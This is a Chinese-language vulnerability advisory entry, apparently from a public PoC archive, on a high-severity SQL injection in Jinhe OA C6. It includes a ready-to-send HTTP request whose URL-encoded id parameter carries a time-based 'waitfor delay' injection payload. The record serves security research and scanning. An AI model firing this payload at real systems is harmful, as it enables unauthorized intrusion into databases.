---
title: 金和OA C6 AppraiseScoreUpdate.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2024-07-26'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/69218fca-846a-4400-994f-36eb931eb02f
biupoc_url: https://poc.biu.life/ti/oGT45zuu0t3qJa-GdBT1f5cEGuRGWLPcszhUbA6Sfqe7YWy779SP5Bim92bPLV4UJ33rr1bSPM8ua9PUlajqvn2Ad6yycSnGP0f8Ohk
references:
- https://stack.chaitin.com/vuldb/detail/69218fca-846a-4400-994f-36eb931eb02f
---

# 金和OA C6 AppraiseScoreUpdate.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oGT45zuu0t3qJa-GdBT1f5cEGuRGWLPcszhUbA6Sfqe7YWy779SP5Bim92bPLV4UJ33rr1bSPM8ua9PUlajqvn2Ad6yycSnGP0f8Ohk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2024-07-26
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /c6/Jhsoft.Web.Appraise/AppraiseScoreUpdate.aspx/?id=%31%27%77%61%69%74%66%6f%72%20%64%65%6c%61%79%20%27%30%3a%30%3a%35%27%2d%2d HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
```

独立文件：[`pocs/2024/2024_金和oa-c6-appraisescoreupdate-aspx-sql注入漏洞.http`](../../pocs/2024/2024_金和oa-c6-appraisescoreupdate-aspx-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/69218fca-846a-4400-994f-36eb931eb02f
